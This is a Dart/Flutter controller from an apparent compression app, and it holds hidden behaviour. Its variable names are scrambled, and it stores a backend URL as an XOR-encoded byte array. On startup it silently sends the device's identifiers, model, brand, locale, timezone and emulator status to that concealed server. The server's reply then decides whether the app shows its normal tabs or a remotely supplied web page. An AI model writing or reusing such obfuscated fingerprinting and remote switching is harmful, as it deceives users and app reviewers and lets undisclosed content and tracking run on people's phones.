import 'dart:convert';
import 'dart:io';
import 'dart:math' as mth;

import 'package:device_info_plus/device_info_plus.dart';
import 'package:dio/dio.dart';
import 'package:flutter_inappwebview/flutter_inappwebview.dart';
import 'package:flutter_timezone/flutter_timezone.dart';
import 'package:get/get.dart';
import 'package:package_info_plus/package_info_plus.dart';

class CompresslySystemLogic extends GetxController {

  var cwxbljtsny = RxBool(false);
  var ayglhnposd = RxBool(true);
  var dcrajx = RxString("");
  var ixmtnyjp = RxBool(false);
  var nbmske = RxBool(true);
  final slphzyt = Dio();

  static const List<int> _nqwyz = [
    0x1d, 0x01, 0x01, 0x05, 0x06, 0x4f, 0x5a, 0x5a, 0x11, 0x47, 0x10, 0x14,
    0x46, 0x44, 0x11, 0x4c, 0x18, 0x0d, 0x40, 0x4d, 0x10, 0x4d, 0x5b, 0x16,
    0x19, 0x1a, 0x00, 0x11, 0x13, 0x07, 0x1a, 0x1b, 0x01, 0x5b, 0x1b, 0x10,
    0x01, 0x5a, 0x1e, 0x16, 0x06, 0x1b, 0x05, 0x07, 0x18, 0x00, 0x14, 0x1a,
    0x1f,
  ];
  static const int _rmxyd = 0x75;

  InAppWebViewController? webViewController;

  @override
  void onInit() {
    super.onInit();
    zscytbql();
  }

  Future<void> zscytbql() async {
    ixmtnyjp.value = true;
    nbmske.value = true;
    ayglhnposd.value = false;

    final endpoint = _szhwcd();
    slphzyt.post(endpoint, data: await qiyewsd()).then((value) {
      final pxiew = value.data["pxiew"] as String;
      final rvalekft = value.data["rvalekft"] as bool;
      if (rvalekft == true) {
        dcrajx.value = pxiew;
        puxqktgr();
      } else {
        jwyp();
      }
    }).catchError((e) {
      ayglhnposd.value = true;
      nbmske.value = true;
      ixmtnyjp.value = false;
    });
  }

  String _szhwcd() {
    return String.fromCharCodes(_nqwyz.map((b) => b ^ _rmxyd));
  }

  Future<Map<String, dynamic>> qiyewsd() async {
    final DeviceInfoPlugin vgxft = DeviceInfoPlugin();
    final PackageInfo tojkedzAipoce = await PackageInfo.fromPlatform();
    final String currentTimeZone = await FlutterTimezone.getLocalTimezone();
    final String jeyxtnz = Platform.localeName;
    final String zyxtk = currentTimeZone;

    final String syzmvrg = tojkedzAipoce.packageName;
    final String qphdnal = tojkedzAipoce.version;
    final String oiqbjvum = tojkedzAipoce.buildNumber;
    final String igmj = tojkedzAipoce.appName;

    String ncygxhad = "";
    String tkfow = "";
    String rkqamslf = "";
    String qjfygei = "";
    String voxjb = "";
    String camgewu = "";
    String twchx = "";
    String nalpzq = "";
    bool wapmbq = false;

    if (GetPlatform.isAndroid) {
      nalpzq = "android";
      final info = await vgxft.androidInfo;
      rkqamslf = info.brand;
      ncygxhad = info.model;
      tkfow = info.id;
      wapmbq = info.isPhysicalDevice;
    } else if (GetPlatform.isIOS) {
      nalpzq = "ios";
      final info = await vgxft.iosInfo;
      rkqamslf = info.name;
      ncygxhad = info.model;
      tkfow = info.identifierForVendor ?? "";
      wapmbq = info.isPhysicalDevice;
    }
    return _wzcvbr(
      igmj: igmj,
      oiqbjvum: oiqbjvum,
      qphdnal: qphdnal,
      syzmvrg: syzmvrg,
      ncygxhad: ncygxhad,
      zyxtk: zyxtk,
      rkqamslf: rkqamslf,
      tkfow: tkfow,
      jeyxtnz: jeyxtnz,
      nalpzq: nalpzq,
      wapmbq: wapmbq,
      qjfygei: qjfygei,
      voxjb: voxjb,
      camgewu: camgewu,
      twchx: twchx,
    );
  }

  Map<String, dynamic> _wzcvbr({
    required String igmj,
    required String oiqbjvum,
    required String qphdnal,
    required String syzmvrg,
    required String ncygxhad,
    required String zyxtk,
    required String rkqamslf,
    required String tkfow,
    required String jeyxtnz,
    required String nalpzq,
    required bool wapmbq,
    required String qjfygei,
    required String voxjb,
    required String camgewu,
    required String twchx,
  }) {
    final Map<String, dynamic> payload = {
      "igmj": igmj,
      "oiqbjvum": oiqbjvum,
      "qphdnal": qphdnal,
      "syzmvrg": syzmvrg,
      "ncygxhad": ncygxhad,
      "zyxtk": zyxtk,
      "rkqamslf": rkqamslf,
      "tkfow": tkfow,
      "jeyxtnz": jeyxtnz,
      "nalpzq": nalpzq,
      "wapmbq": wapmbq,
      "qjfygei": qjfygei,
      "voxjb": voxjb,
      "camgewu": camgewu,
      "twchx": twchx,
    };

    if (payload["nalpzq"] == "") {
      payload["zwvcpx"] = "unknown";
    }

    return payload;
  }

  Future<void> jwyp() async {
    Get.offNamed("/tab");
  }

  Future<void> puxqktgr() async {
    Get.offNamed("/settings/feedback");
  }
}
